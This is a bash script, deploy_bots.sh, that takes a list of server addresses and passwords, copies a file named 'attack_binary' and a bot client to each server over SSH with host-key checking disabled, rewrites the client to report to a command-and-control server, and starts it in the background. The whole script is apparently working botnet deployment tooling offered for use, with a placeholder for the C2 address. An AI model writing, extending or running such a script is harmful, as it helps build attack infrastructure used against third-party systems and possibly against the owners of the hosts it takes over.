#!/bin/bash
# deploy_bots.sh – Deploy bot client to multiple VPS

C2_IP="YOUR_API_VPS_IP"   # CHANGE THIS

while IFS=',' read -r IP USER PASS PORT; do
    echo "Deploying to $IP..."
    sshpass -p "$PASS" scp -P ${PORT:-22} -o StrictHostKeyChecking=no \
        attack_binary bot_client.py $USER@$IP:/tmp/
    
    sshpass -p "$PASS" ssh -p ${PORT:-22} -o StrictHostKeyChecking=no $USER@$IP << EOF
        apt update && apt install -y python3 python3-pip
        pip3 install requests
        chmod +x /tmp/attack_binary
        sed -i 's|C2_SERVER = .*|C2_SERVER = "http://$C2_IP:5000"|g' /tmp/bot_client.py
        pkill -f bot_client.py || true
        nohup python3 /tmp/bot_client.py > /var/log/bot.log 2>&1 &
        echo "✅ Bot running on \$(hostname)"
EOF
    echo "Done with $IP"
done < bots_list.txt